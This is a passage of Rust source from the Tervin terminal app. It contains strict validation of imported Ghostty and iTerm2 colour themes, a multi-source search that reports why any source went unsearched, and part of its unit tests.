/// So a whole Ghostty config is refused by what stopped it (#337) rather than as "not a
/// theme": the first such key when [`GHOSTTY_OPTIONS`] holds it, its line number when not.
/// Only for a lowercase `key-name`, as Ghostty spells every option, in a file that also sets
/// a colour key, so an `.env` or an ssh key still gets the sentence that says nothing of it.
fn ghostty_stray_option(text: &str) -> Option<String> {
    let mut colour = false;
    let mut stray = None;
    for (at, line) in text.lines().map(str::trim).enumerate() {
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        let key = line.split_once('=')?.0.trim();
        let option = (1..=64).contains(&key.len())
            && key.starts_with(|c: char| c.is_ascii_lowercase())
            && key
                .bytes()
                .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'-');
        if key == "palette" || GHOSTTY_KEYS.contains(&key) {
            colour = true;
        } else if !option {
            return None;
        } else if stray.is_none() {
            stray = Some(if GHOSTTY_OPTIONS.contains(&key) {
                format!("sets {key}, which is not a colour")
            } else {
                format!("sets something other than a colour on line {}", at + 1)
            });
        }
    }
    stray.filter(|_| colour)
}

/// Whether `key` names one of the colours iTerm2 writes into a scheme, in either of the
/// light and dark variants it can also write.
fn iterm_colour_key(key: &str) -> bool {
    const NAMED: [&str; 13] = [
        "Background",
        "Foreground",
        "Bold",
        "Cursor",
        "Cursor Text",
        "Cursor Guide",
        "Selection",
        "Selected Text",
        "Link",
        "Badge",
        "Tab",
        "Underline",
        "Match Background",
    ];
    let key = key
        .strip_suffix(" (Light)")
        .or_else(|| key.strip_suffix(" (Dark)"))
        .unwrap_or(key);
    let Some(name) = key.strip_suffix(" Color") else {
        return false;
    };
    match name.strip_prefix("Ansi ") {
        Some(n) => (1..=2).contains(&n.len()) && n.parse::<u8>().is_ok_and(|n| n < 16),
        None => NAMED.contains(&name),
    }
}

/// An iTerm2 colour scheme rebuilt from its colours alone, or None when it is not one.
///
/// Parsed rather than matched, because a property list can spell one value several ways and
/// a pattern over its text would be a second, weaker parser. Every entry must be a colour
/// iTerm2 names, holding red, green and blue numbers and nothing but those, alpha and a short
/// colour space name, so iTerm2's whole preferences file is refused. The answer is the parsed
/// dictionary written out again, so a comment or a value a duplicate key overwrote never
/// reaches the webview (review of #574).
///
/// The nesting is bounded before the parse, because a parsed value is dropped recursively and
/// arrays nested a few hundred thousand deep fit under the size cap. A scheme is a plist, a
/// dictionary and a dictionary in it, and holds no array.
fn itermcolors_colours(text: &str) -> Option<String> {
    if text.contains("<array") {
        return None;
    }
    let mut depth = 0usize;
    for (at, _) in text.match_indices('<') {
        let rest = &text[at..];
        if rest.starts_with("</dict") {
            depth = depth.saturating_sub(1);
        } else if rest.starts_with("<dict") && !rest.starts_with("<dict/") {
            depth += 1;
            if depth > 2 {
                return None;
            }
        }
    }
    let Ok(plist::Value::Dictionary(top)) = plist::Value::from_reader_xml(text.as_bytes()) else {
        return None;
    };
    let component = |(key, value): (&String, &plist::Value)| match key.as_str() {
        "Red Component" | "Green Component" | "Blue Component" | "Alpha Component" => {
            value.as_real().is_some() || value.as_signed_integer().is_some()
        }
        "Color Space" => value.as_string().is_some_and(|space| {
            space.len() <= 32 && space.bytes().all(|b| b.is_ascii_alphanumeric())
        }),
        _ => false,
    };
    let colours = !top.is_empty()
        && top.iter().all(|(key, value)| {
            iterm_colour_key(key)
                && value.as_dictionary().is_some_and(|colour| {
                    ["Red Component", "Green Component", "Blue Component"]
                        .iter()
                        .all(|c| colour.contains_key(c))
                        && colour.iter().all(component)
                })
        });
    if !colours {
        return None;
    }
    let mut written = Vec::new();
    plist::Value::Dictionary(top)
        .to_writer_xml(&mut written)
        .ok()?;
    String::from_utf8(written).ok()
}

/// Read a theme file the user picked, and return it only if it is one.
///
/// The narrowing is the whole point of the command existing. Handing back whatever bytes
/// are at a path would put a general "read any file" primitive on the webview's side of
/// the boundary, which is a far wider grant than importing a theme needs — so the text
/// comes back only when it parses as JSON shaped like a theme, or is one of the two
/// foreign formats, rebuilt from their colours alone: [`ghostty_colours`] and
/// [`itermcolors_colours`]. Pointed at an ssh key or an `.env`, this returns an error
/// naming the file and never a byte of its contents.
///
/// Not a claim about a hostile webview, for the reason [`open_path`] states about
/// itself: anything that can call this can call it again with another path. What it
/// removes is a standing ability to read arbitrary files that nothing here needs.
fn read_theme_file(path: &Path) -> Result<String> {
    let metadata = std::fs::metadata(path).map_err(|e| {
        CommandError::new(
            "no_such_path",
            format!("{} cannot be read: {e}", path.display()),
        )
    })?;
    if !metadata.is_file() {
        return Err(CommandError::new(
            "not_a_theme",
            format!("{} is not a file.", path.display()),
        ));
    }
    if metadata.len() > MAX_THEME_FILE {
        return Err(CommandError::new(
            "not_a_theme",
            format!(
                "{} is {} bytes. A theme file is a few kilobytes, so nothing over {} is read.",
                path.display(),
                metadata.len(),
                MAX_THEME_FILE
            ),
        ));
    }

    // `read_to_string` rather than `read`: a file that is not UTF-8 fails here, with an
    // error that names the file and quotes none of it.
    let text = std::fs::read_to_string(path).map_err(|e| {
        CommandError::new(
            "not_a_theme",
            format!("{} cannot be read as text: {e}", path.display()),
        )
    })?;
    // Not JSON: the two formats other terminals write, each held to colours alone (#574).
    let Ok(document) = serde_json::from_str::<serde_json::Value>(&text) else {
        if let Some(colours) = ghostty_colours(&text).or_else(|| itermcolors_colours(&text)) {
            return Ok(colours);
        }
        if let Some(stray) = ghostty_stray_option(&text) {
            return Err(CommandError::new(
                "not_a_theme",
                format!(
                    "{} {stray}. Only a Ghostty theme holding nothing but its colours is read, \
                     so a whole config is refused rather than half used.",
                    path.display()
                ),
            ));
        }
        return Err(CommandError::new(
            "not_a_theme",
            format!(
                "{} is not a theme file: Tervin reads its own palette files, Ghostty themes \
                 and iTerm2 .itermcolors schemes.",
                path.display()
            ),
        ));
    };
    if !looks_like_a_theme(&document) {
        return Err(CommandError::new(
            "not_a_theme",
            format!(
                "{} is JSON, but not a theme: a theme carries id, name and note, and the \
                 ansi colour table.",
                path.display()
            ),
        ));
    }
    Ok(text)
}

/// Write a theme to a file the user keeps, and answer with where it went.
///
/// Takes the document rather than a path. The destination is Tervin's own themes
/// directory and the file name comes from the theme's id, so the webview names no part
/// of the path — which is why this command is not in the audit at the top of this file
/// and its sibling [`theme_import`] is.
#[tauri::command]
pub async fn theme_export(theme: String) -> Result<String> {
    blocking(move || write_theme_file(&themes_dir(), &theme).map(|p| p.display().to_string())).await
}

/// Read back a theme file, so a theme can be moved between machines.
#[tauri::command]
pub async fn theme_import(path: String) -> Result<String> {
    blocking(move || read_theme_file(Path::new(&path))).await
}

// ======================================================== universal search
//
// One query, every store Tervin keeps, each answer labelled by where it came from.
// This crate is where it can live at all: `Store`, `GitService` and `FileIndex` meet
// on `AppState` and nowhere below it, and giving a lower crate a second one of them
// would be exactly the dependency the layout exists to prevent.
//
// **The spec's ten sources are not ten indexes, and collapsing them is the honest
// reading rather than a shortcut.** `docs/v1/specs/17-universal-search.md` lists
// scrollback, Blocks, commands, output, errors, files, prompts, summaries, tasks,
// commits and sessions. Commands, output and errors are three *columns of one Block*:
// `blocks_fts` already indexes the command and the output together, and "errors" is
// `BlockSummary::error_count` on the row that comes back. Three fan-out arms over one
// index would return the same Block three times and call it three findings. They become
// content-type filters in 17.3, which is where a filter belongs.
//
// What is here: Blocks, agent prompts, project files, commits — the four the slice's
// exit criteria name. What is not: sessions, which say so rather than returning an
// empty list (see [`SearchSource::Sessions`]); live scrollback across panes, which is
// the rest of 17.2 and needs the panes themselves; and tasks, which need spec 16.
//
// Ranking *between* sources is deliberately absent. Hits come back source by source in
// the order of [`SearchResults::sources`], because a single merged order needs a score
// comparable across a FTS5 rank, a fuzzy path score and a commit date — which is 17.4's
// problem and not one to guess at here.

/// Where one hit came from.
///
/// A closed set, and one member of it never produces a hit: see [`Self::Sessions`].
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum SearchSource {
    /// Persisted Blocks: the command, its output, its tags, its note, and any
    /// annotation written on a range of it.
    Blocks,
    /// Prompts the user wrote and replies agents gave.
    Prompts,
    /// Paths in the project index.
    Files,
    /// Commits in the repository the project is in.
    Commits,
    /// Declared absent, and the reason travels with it.
    ///
    /// The history schema has no session record to search — `blocks`, `events`,
    /// `threads`, `audit`, `workspaces`, `pane_scrollback`, `saved_commands`,
    /// `recent_dirs`, `kv`, and nothing else — and `blocks.session_id` is a column
    /// with no table behind it. Reporting zero matches would be a claim about data
    /// Tervin does not keep, so this source is always `unavailable` with the sentence
    /// that says why.
    Sessions,
}

/// What one source had to say, present whether or not it found anything.
///
/// The reason this is not just a count: an empty list and a source that could not be
/// asked are different facts, and a search that renders them the same way tells the
/// user "nothing matched" about a store it never read.
#[derive(Debug, Clone, Serialize)]
pub struct SourceReport {
    pub source: SearchSource,
    /// How many of [`SearchResults::hits`] this source contributed.
    pub matches: usize,
    /// Why this source answered nothing at all. `None` means it answered.
    pub unavailable: Option<String>,
    /// What a `matches: 0` from this source does not rule out.
    ///
    /// Set only where the search was bounded *before* matching began, which is a
    /// different thing from a result limit. FTS5 and the fuzzy matcher both consider
    /// every row and hand back the best `limit` of them; `git log` and the project
    /// index walk stop early, so a miss there is not evidence of absence.
    pub partial: Option<String>,
}

/// One thing a search found, tagged by what kind of thing it is.
///
/// Each variant carries the type that surface already draws, rather than a flattened
/// row of its own: a Block hit is a `BlockSummary` because that is what History renders
/// and what `blockOutput` acts on, and re-describing it here would be a second shape to
/// keep in step with the first.
#[derive(Debug, Clone, Serialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum SearchHit {
    /// Boxed because a `BlockSummary` is more than twice the size of any other hit, and
    /// an unboxed variant sets the footprint of every element in `hits` — a thousand
    /// file matches would each carry room for a Block they are not. Serde looks straight
    /// through the box, so the wire shape is the same one History already receives.
    Block {
        block: Box<BlockSummary>,
    },
    Prompt {
        prompt: block_engine::PromptHit,
    },
    File {
        file: file_index::Completion,
    },
    Commit {
        commit: git_service::Commit,
    },
}

/// The eight narrowings the spec asks for, in one object.
///
/// **No source answers all eight, and that is the design rather than a shortfall.** A
/// path in the project index has no branch and no exit status; an event has a runtime, a
/// project and a time and nothing else; a commit has a date and an author. So the rule
/// this whole module turns on is: a source asked a question it cannot answer is reported
/// as *not searched*, with the sentence naming which filter it could not answer — never
/// searched-and-ignored, which would put rows under a filter that did not apply to them,
/// and never silently dropped, which would make the answer look complete.
///
/// [`unanswerable`] is the whole table, in one place, so the interface's copy and the
/// host's behaviour cannot come to disagree about which source knows what.
#[derive(Debug, Clone, Default, Deserialize)]
#[serde(default)]
pub struct SearchFilters {
    /// The project name a Block or an event recorded, which is the directory's own name.
    pub project: Option<String>,
    /// The branch checked out when the command ran.
    pub branch: Option<String>,
    /// The machine OSC 7 last named in the pane.
    pub host: Option<String>,
    /// A runtime id. Blocks are reached through the Threads that runtime ran.
    pub agent: Option<String>,
    pub since: Option<Timestamp>,
    pub until: Option<Timestamp>,
    pub statuses: Vec<BlockStatus>,
    pub tags: Vec<String>,
    /// Only Blocks whose output parsed into at least one error.
    ///
    /// The spec's "Errors" content type, and it is a narrowing of Blocks rather than a
    /// source of its own — a Block's command, its output and its errors are three columns
    /// of one row, and three fan-out arms over one index would return it three times and
    /// call that three findings.
    pub errors_only: bool,
    /// Which sources to ask at all. Empty means all of them.
    ///
    /// The spec's "content type". A source left out of a non-empty list is not reported,
    /// because the user said not to search it — which is the one absence that needs no
    /// explanation, since they are the one who caused it.
    pub kinds: Vec<SearchSource>,
}

impl SearchFilters {
    /// True when nothing is set, so every source can answer.
    fn none_set(&self) -> bool {
        self.project.is_none()
            && self.branch.is_none()
            && self.host.is_none()
            && self.agent.is_none()
            && self.since.is_none()
            && self.until.is_none()
            && self.statuses.is_empty()
            && self.tags.is_empty()
            && !self.errors_only
    }

    /// Whether this source was asked for. An empty content-type list asks for all of them.
    fn wants(&self, source: SearchSource) -> bool {
        self.kinds.is_empty() || self.kinds.contains(&source)
    }
}

/// What to search for.
///
/// A struct rather than three arguments, which is what made the filters a field rather
/// than a parameter list every caller would have to be edited to keep calling.
#[derive(Debug, Clone, Deserialize)]
pub struct SearchRequest {
    pub query: String,
    /// Most hits one source may contribute.
    pub limit: usize,
    #[serde(default)]
    pub filters: SearchFilters,
}

/// The answer, hits and the account of where they came from.
#[derive(Debug, Clone, Serialize)]
pub struct SearchResults {
    /// Every hit, source by source in the order of [`Self::sources`].
    pub hits: Vec<SearchHit>,
    /// One entry per source, always all of them, in a fixed order.
    pub sources: Vec<SourceReport>,
}

impl SearchResults {
    /// Record a source that answered.
    fn answered(&mut self, source: SearchSource, hits: Vec<SearchHit>, partial: Option<String>) {
        self.sources.push(SourceReport {
            source,
            matches: hits.len(),
            unavailable: None,
            partial,
        });
        self.hits.extend(hits);
    }

    /// Record a source that could not be asked, with the sentence saying why.
    fn unavailable(&mut self, source: SearchSource, why: String) {
        self.sources.push(SourceReport {
            source,
            matches: 0,
            unavailable: Some(why),
            partial: None,
        });
    }

    /// One source's report, for a caller that wants to say why a section is empty.
    pub fn source(&self, source: SearchSource) -> Option<&SourceReport> {
        self.sources.iter().find(|r| r.source == source)
    }
}

/// Most hits one source may contribute, whatever a caller asks for.
///
/// The same ceiling [`path_complete`] clamps to, and for the same reason: past a couple
/// of hundred rows nobody is reading the list, and five sources at two hundred each is
/// already more than a keystroke should produce. A caller wanting more is asking the
/// wrong question — it wants a filter, which is 17.3.
const SEARCH_LIMIT_MAX: usize = 200;

/// How many commits are read before any of them are matched.
///
/// The one source whose cost is paid before matching: `git log` formats every commit it
/// walks, so this is a bound on work rather than on results. Five hundred is the same
/// ceiling [`git_log`] gives the Review panel — roughly a month of a busy repository —
/// and what it does not reach is stated on the source report rather than left implied.
const COMMIT_SCAN: usize = 500;

/// Shortest query treated as the start of a sha.
///
/// git's own minimum: it refuses an abbreviation shorter than four characters as
/// ambiguous. Below that a single hex letter answers for a sixteenth of the repository,
/// which is noise arriving where a match should be.
const MIN_SHA_PREFIX: usize = 4;

/// Search every store Tervin keeps, in one pass.
///
/// Separate from [`search_all`] so a test drives what the command runs rather than a
/// second copy of it — the same arrangement as [`attribute_paths`] and [`status_of`].
///
/// `root` is the directory the commit search is asked about. Outside a repository the
/// commits source is *unavailable with a reason*, not empty: "this directory is not a
/// repository" and "this repository has no commit saying that" are different answers
/// and a user acts on them differently.
pub fn search_everything(
    store: &block_engine::Store,
    git: &git_service::GitService,
    files: &file_index::Snapshot,
    root: &Path,
    request: &SearchRequest,
) -> SearchResults {
    // An empty query is not a request for the whole database, and each source would
    // read one as something different if left to itself: `query_blocks` drops the text
    // filter and returns the most recent page, `search_prompts` answers with the most
    // recent transcripts, and an empty fuzzy pattern matches every path in the index.
    // So the guard is here and repeated in each arm, rather than argued about four
    // times. A source that cannot answer *at all* still says so below, because that
    // fact does not depend on what was typed.
    let query = request.query.trim();
    let limit = request.limit.clamp(1, SEARCH_LIMIT_MAX);
    let filters = &request.filters;
    // The name a Block or an event would have recorded for the directory that is open,
    // derived exactly the way `pty_spawn` derives it: the last component of the path.
    // This is what lets a project filter naming the open project leave the two local
    // sources searchable, instead of standing them down over a question they can answer.
    let here = root
        .file_name()
        .and_then(|s| s.to_str())
        .map(str::to_string);
    let mut out = SearchResults {
        hits: Vec::new(),
        sources: Vec::new(),
    };

    // One arm per source, and each begins the same way: was this kind asked for, and can
    // it answer what was asked? A source that is standing down says which filter stood it
    // down, because "0 matches" and "nobody looked" are the two facts `SourceReport`
    // exists to keep apart.
    if filters.wants(SearchSource::Blocks) {
        match matching_blocks(store, query, limit, filters) {
            Ok(hits) => out.answered(SearchSource::Blocks, hits, None),
            Err(why) => out.unavailable(SearchSource::Blocks, why),
        }
    }

    if filters.wants(SearchSource::Prompts) {
        match unanswerable(SearchSource::Prompts, filters, here.as_deref()) {
            Some(why) => out.unavailable(SearchSource::Prompts, why),
            None => match matching_prompts(store, query, limit, filters) {
                Ok(hits) => out.answered(SearchSource::Prompts, hits, None),
                Err(why) => out.unavailable(SearchSource::Prompts, why),
            },
        }
    }

    if filters.wants(SearchSource::Files) {
        match unanswerable(SearchSource::Files, filters, here.as_deref()) {
            Some(why) => out.unavailable(SearchSource::Files, why),
            None => {
                let (found, partial) = matching_files(files, query, limit);
                out.answered(SearchSource::Files, found, partial);
            }
        }
    }

    if filters.wants(SearchSource::Commits) {
        match unanswerable(SearchSource::Commits, filters, here.as_deref()) {
            Some(why) => out.unavailable(SearchSource::Commits, why),
            None => match matching_commits(git, root, query, limit, filters) {
                Ok((hits, partial)) => out.answered(SearchSource::Commits, hits, partial),
                Err(why) => out.unavailable(SearchSource::Commits, why),
            },
        }
    }

    if filters.wants(SearchSource::Sessions) {
        out.unavailable(
            SearchSource::Sessions,
            "Tervin keeps no session records, so there is nothing here to search. A Block \
             carries the id of the session it ran in and nothing stores what that session \
             was."
                .to_string(),
        );
    }

    out
}

/// Which filter, if any, stands a source down — and the sentence saying so.
///
/// **The one place the table lives.** Each source is asked only about columns it has, and
/// what it does not have is named rather than ignored: a search that quietly dropped a
/// branch filter for the Files section would put paths under a heading that says "branch
/// v1" and mean nothing by it.
///
/// [`SearchSource::Blocks`] is absent because a Block carries all eight — it is the row
/// the filters were designed against — and [`SearchSource::Sessions`] is absent because
/// it is unavailable for a reason that has nothing to do with what was asked.
///
/// `here` is the name of the open project, and it is why `project` is not simply
/// unanswerable for the two local sources: the index and the repository *are* that
/// project, so a filter naming it is a question they answer trivially and any other
/// project is one they cannot see.
fn unanswerable(source: SearchSource, f: &SearchFilters, here: Option<&str>) -> Option<String> {
    if f.none_set() {
        return None;
    }
    let elsewhere = |f: &SearchFilters| f.project.as_deref().is_some_and(|p| Some(p) != here);

    let (unanswered, because): (Vec<&str>, &str) = match source {
        SearchSource::Prompts => {
            let mut names = Vec::new();
            if f.branch.is_some() {
                names.push("branch");
            }
            if f.host.is_some() {
                names.push("host");
            }
            if !f.statuses.is_empty() {
                names.push("status");
            }
            if !f.tags.is_empty() {
                names.push("tag");
            }
            if f.errors_only {
                names.push("errors");
            }
            (
                names,
                "an event records which runtime said it, in which project, and when; a \
                 prompt has no branch, machine, tag or exit status",
            )
        }
        SearchSource::Files => {
            let mut names = Vec::new();
            if f.branch.is_some() {
                names.push("branch");
            }
            if f.host.is_some() {
                names.push("host");
            }
            if f.agent.is_some() {
                names.push("agent");
            }
            if f.since.is_some() || f.until.is_some() {
                names.push("date");
            }
            if !f.statuses.is_empty() {
                names.push("status");
            }
            if !f.tags.is_empty() {
                names.push("tag");
            }
            if f.errors_only {
                names.push("errors");
            }
            if elsewhere(f) {
                names.push("project");
            }
            (
                names,
                "the index holds the paths in the open project's working tree and nothing \
                 else about them",
            )
        }
        SearchSource::Commits => {
            let mut names = Vec::new();
            // A branch filter's vocabulary comes from Blocks, so it can name a branch this
            // repository deleted months ago — which is the point of it, and also why
            // `git log` cannot be pointed at it.
            if f.branch.is_some() {
                names.push("branch");
            }
            if f.host.is_some() {
                names.push("host");
            }
            if f.agent.is_some() {
                names.push("agent");
            }
            if !f.statuses.is_empty() {
                names.push("status");
            }
            if !f.tags.is_empty() {
                names.push("tag");
            }
            if f.errors_only {
                names.push("errors");
            }
            if elsewhere(f) {
                names.push("project");
            }
            (
                names,
                "a commit carries an author and a date; the branch filter's vocabulary is \
                 built from Blocks and can name a branch this repository no longer has",
            )
        }
        SearchSource::Blocks | SearchSource::Sessions => (Vec::new(), ""),
    };

    if unanswered.is_empty() {
        return None;
    }
    Some(format!(
        "Not searched, because {because}. {} {} set.",
        list_of(&unanswered),
        if unanswered.len() == 1 { "is" } else { "are" }
    ))
}

/// "branch", "branch and host", "branch, host and tag" — with the filter names capitalised
/// as the chips spell them.
fn list_of(names: &[&str]) -> String {
    match names {
        [] => String::new(),
        [one] => one.to_string(),
        [rest @ .., last] => format!("{} and {last}", rest.join(", ")),
    }
}

/// Blocks whose command, output, tags, note or annotations match.
///
/// One call into `query_blocks`, which is already the two-index FTS5 query History
/// runs. A second index over the same rows would drift from it the first time either
/// one gained a column — and it is where all eight filters land, because every one of
/// them is a column on the row it returns.
fn matching_blocks(
    store: &block_engine::Store,
    query: &str,
    limit: usize,
    filters: &SearchFilters,
) -> std::result::Result<Vec<SearchHit>, String> {
    if query.is_empty() {
        return Ok(Vec::new());
    }
    store
        .query_blocks(&BlockFilter {
            text: Some(query.to_string()),
            project: filters.project.clone(),
            branch: filters.branch.clone(),
            host: filters.host.clone(),
            agent: filters.agent.clone(),
            statuses: filters.statuses.clone(),
            tags: filters.tags.clone(),
            errors_only: filters.errors_only,
            since: filters.since,
            until: filters.until,
            limit,
            ..BlockFilter::default()
        })
        .map(|blocks| {
            blocks
                .into_iter()
                .map(|block| SearchHit::Block {
                    block: Box::new(block),
                })
                .collect()
        })
        .map_err(|e| format!("Block history could not be searched: {e}"))
}

/// Prompts the user wrote and replies agents gave.
///
/// Deliberately `search_prompts` and never a wider query over `events`. That function
/// indexes what was *said* and excludes reasoning passages, which is a decision with a
/// reason — a predecessor's thinking read back as established fact is the failure it
/// prevents — and a fan-out is exactly where somebody widens a query to "find more"
/// and reintroduces it. `a_reasoning_passage_is_never_returned_by_universal_search`
/// asserts it again from this layer so that cannot happen quietly.
fn matching_prompts(
    store: &block_engine::Store,
    query: &str,
    limit: usize,
    filters: &SearchFilters,
) -> std::result::Result<Vec<SearchHit>, String> {
    if query.is_empty() {
        return Ok(Vec::new());
    }
    store
        .search_prompts_filtered(
            query,
            limit,
            // Only the three an event records. The five it does not are what
            // [`unanswerable`] stood this source down for before it got here, so there is
            // nothing being dropped on the floor at this line.
            &PromptFilter {
                agent: filters.agent.clone(),
                project: filters.project.clone(),
                since: filters.since,
                until: filters.until,
            },
        )
        .map(|found| {
            found
                .into_iter()
                .map(|prompt| SearchHit::Prompt { prompt })
                .collect()
        })
        .map_err(|e| format!("Agent history could not be searched: {e}"))
}

/// Project files, ranked by the matcher `path_complete` uses.
///
/// The second return is what the answer does not cover: a walk that hit
/// [`file_index::MAX_ENTRIES`] or the time budget has files it never saw, and the
/// snapshot already records that it was cut short. Nothing here re-walks or re-ranks.
fn matching_files(
    files: &file_index::Snapshot,
    query: &str,
    limit: usize,
) -> (Vec<SearchHit>, Option<String>) {
    if query.is_empty() {
        return (Vec::new(), None);
    }
    // `rank` hands back the candidate strings it was given, so directory-ness has to be
    // looked up again rather than carried through — the same lookup `FileIndex::complete`
    // makes, for the same reason.
    let dirs: std::collections::HashSet<&str> = files
        .entries
        .iter()
        .filter(|e| e.is_dir)
        .map(|e| e.path.as_str())
        .collect();

    let hits = file_index::rank(query, files.entries.iter().map(|e| e.path.as_str()), limit)
        .into_iter()
        .map(|(path, m)| SearchHit::File {
            file: file_index::Completion {
                is_dir: dirs.contains(path),
                path: path.to_string(),
                score: m.score,
                positions: m.positions,
            },
        })
        .collect();

    let partial = files.truncated.then(|| {
        format!(
            "The project index stopped at {} entries, so files past that were not searched.",
            files.entries.len()
        )
    });
    (hits, partial)
}

/// Commits whose subject, author or sha answers to the query.
///
/// `git log` and a filter in Rust rather than `git log --grep`, for two reasons that
/// both matter. `--grep` searches the message, so it cannot match a sha prefix at all —
/// and typing the first characters of a sha is how somebody finds the commit already in
/// front of them. And the marker argument that makes [`git_service::Commit::external`]
/// true lives in the existing call, so reading the log the same way every other surface
/// does is what keeps "Tervin made this" from becoming two answers.
fn matching_commits(
    git: &git_service::GitService,
    root: &Path,
    query: &str,
    limit: usize,
    filters: &SearchFilters,
) -> std::result::Result<(Vec<SearchHit>, Option<String>), String> {
    // Checked before the query is looked at: whether there is a repository here is a
    // fact about the directory, not about what was typed.
    let Some(repo) = git.repo_root(root) else {
        return Err(format!(
            "{} is not a git repository, so there are no commits to search.",
            root.display()
        ));
    };
    if query.is_empty() {
        return Ok((Vec::new(), None));
    }

    let log = git
        .log(&repo, COMMIT_SCAN, Some(TERVIN_COMMIT_MARKER))
        .map_err(|e| {
            format!(
                "The commit log of {} could not be read: {e}",
                repo.display()
            )
        })?;
    // A full scan is a repository shorter than the bound; anything at the bound was cut
    // off at some commit, and everything before it went unread.
    let partial = (log.len() >= COMMIT_SCAN).then(|| {
        format!("Only the {COMMIT_SCAN} most recent commits were searched, not the whole history.")
    });

    let needle = query.to_lowercase();
    let hits = log
        .into_iter()
        .filter(|commit| commit_answers_to(commit, &needle))
        .filter(|commit| commit_is_within(commit, filters))
        .take(limit)
        .map(|commit| SearchHit::Commit { commit })
        .collect();
    Ok((hits, partial))
}

/// Whether one commit answers to `needle`, which is already lower-cased.
fn commit_answers_to(commit: &git_service::Commit, needle: &str) -> bool {
    // `%H` is lower-case hex, so the lower-cased needle compares directly, and the
    // short sha is a prefix of the full one and needs no second test.
    (needle.len() >= MIN_SHA_PREFIX && commit.sha.starts_with(needle))
        || commit.subject.to_lowercase().contains(needle)
        || commit.author_name.to_lowercase().contains(needle)
}

/// Whether one commit falls inside the date filter, which is the only one it can answer.
///
/// A commit whose date cannot be parsed is **kept**, not dropped. `%aI` is strict ISO
/// 8601 and this should never happen; if it does, the failure that hides a commit from a
/// search is worse than the one that shows an extra — and the second is visible.
fn commit_is_within(commit: &git_service::Commit, filters: &SearchFilters) -> bool {
    if filters.since.is_none() && filters.until.is_none() {
        return true;
    }
    let Ok(at) = chrono::DateTime::parse_from_rfc3339(&commit.date) else {
        return true;
    };
    let at = at.with_timezone(&chrono::Utc);
    filters.since.is_none_or(|since| at >= since) && filters.until.is_none_or(|until| at <= until)
}

/// Search Blocks, agent history, project files and commits in one pass.
#[tauri::command]
pub async fn search_all(
    state: State<'_, Arc<AppState>>,
    request: SearchRequest,
) -> Result<SearchResults> {
    let store = state.store.clone();
    let git = state.git.clone();
    // Taken here rather than inside the closure: the snapshot is an `Arc` swap and
    // holding the index lock across a thread hop would put a rebuild behind a search.
    let files = state.files.snapshot();
    let root = state.project_root();
    blocking(move || Ok(search_everything(&store, &git, &files, &root, &request))).await
}

#[cfg(test)]
mod tests {
    use super::*;

    /// A Codex app-server session as it resumes under a hold: read-only, and refusing wider.
    struct HeldCodex;

    #[async_trait::async_trait]
    impl agent_runtime::AgentSession for HeldCodex {
        async fn send_input(
            &self,
            _: String,
            _: Vec<agent_runtime::Attachment>,
        ) -> std::result::Result<agent_runtime::runtime::Sent, agent_runtime::RuntimeError>
        {
            Err(agent_runtime::RuntimeError::SessionEnded)
        }
        async fn interrupt(&self) -> std::result::Result<(), agent_runtime::RuntimeError> {
            Ok(())
        }
        async fn set_permission_mode(
            &self,
            mode: &str,
        ) -> std::result::Result<(), agent_runtime::RuntimeError> {
            Err(agent_runtime::RuntimeError::Unsupported {
                runtime: "codex".into(),
                feature: format!("{mode}: a wider sandbox on this Thread"),
            })
        }
        fn session_metadata(&self) -> agent_runtime::SessionMetadata {
            agent_runtime::SessionMetadata {
                permission_mode: Some("read-only".into()),
                ..Default::default()
            }
        }
        fn permissions(&self) -> agent_runtime::runtime::PermissionState {
            agent_runtime::runtime::PermissionState {
                mode: "read-only".into(),
                tervin_can_intercept: true,
                explanation: String::new(),
                denials: Vec::new(),
            }
        }
        fn diagnostics(&self) -> Vec<agent_runtime::runtime::RuntimeDiagnostic> {
            Vec::new()
        }
        fn capabilities(&self) -> tervin_core::Capabilities {
            tervin_core::Capabilities::unknown(tervin_core::Tier::Structured)
        }
        fn is_running(&self) -> bool {
            true
        }
        async fn shutdown(&self) -> std::result::Result<(), agent_runtime::RuntimeError> {
            Ok(())
        }
    }

    #[tokio::test]
    async fn a_codex_thread_held_read_only_resumes_read_only_though_it_asked_for_workspace_write() {
        // Build review P2: launched under a Role with neither edit nor shell, the record keeps
        // the profile's `workspace-write`; restoring it on resume was refused by the hold and
        // the resumed session stopped. The hold is what it ran in, so nothing is restored.
        let held = |tools: &[tervin_core::ToolKind], level| {
            let mut thread = launched_thread(
                tervin_core::AgentIdentity::new("codex", "Codex", tervin_core::Tier::Structured),
                ThreadId::new(),
                "/w".into(),
                "t".into(),
                Some(tervin_core::ThreadRole {
                    id: tervin_core::RoleId::new(),
                    name: "Reviewer".into(),
                    glyph: None,
                    colour: "#000000".into(),
                    permission: level,
                    tools: Some(tools.iter().copied().collect()),
                }),
            );
            thread.launch = Some(tervin_core::thread::LaunchRecord {
                profile_id: "codex".into(),
                identity: String::new(),
                model: None,
                effort: None,
                permission_mode: Some("workspace-write".into()),
                project: None,
                repo: None,
                commit: None,
                tier: Default::default(),
                task_id: None,
                port: None,
            });
            thread
        };
        use tervin_core::{PermissionLevel, ToolKind::*};
        for thread in [
            held(&[Read], PermissionLevel::AsRules),
            held(&tervin_core::ToolKind::ALL, PermissionLevel::Plan),
        ] {
            assert_eq!(resumed_as_launched(&thread, &HeldCodex).await, Ok(()));
        }
        // A Thread that could write is still put back in the mode it ran in.
        let open = held(&[Read, Shell], PermissionLevel::AsRules);
        assert!(resumed_as_launched(&open, &HeldCodex).await.is_err());
    }
    use std::cell::RefCell;

    #[test]
    fn the_skills_view_carries_no_file_body() {
        // Spec 038, part B: names, sizes, the frontmatter and a digest cross to the window; no
        // `SKILL.md` body, script or reference does.
        let home = tempfile::tempdir().unwrap();
        let project = tempfile::tempdir().unwrap();
        let folder = home.path().join(".claude/skills/pdf");
        std::fs::create_dir_all(folder.join("scripts")).unwrap();
        std::fs::write(
            folder.join("SKILL.md"),
            "---\nname: pdf\ndescription: Reads PDFs.\n---\nBODY-MARKER-7f3a\n",
        )
        .unwrap();
        std::fs::write(folder.join("scripts/run.sh"), "echo SCRIPT-MARKER-91c2\n").unwrap();
        let view = skills_view(project.path(), home.path());
        assert_eq!(view.discovered.skills.len(), 1, "{:?}", view.discovered);
        let wire = serde_json::to_string(&view).unwrap();
        assert!(wire.contains("Reads PDFs."), "{wire}");
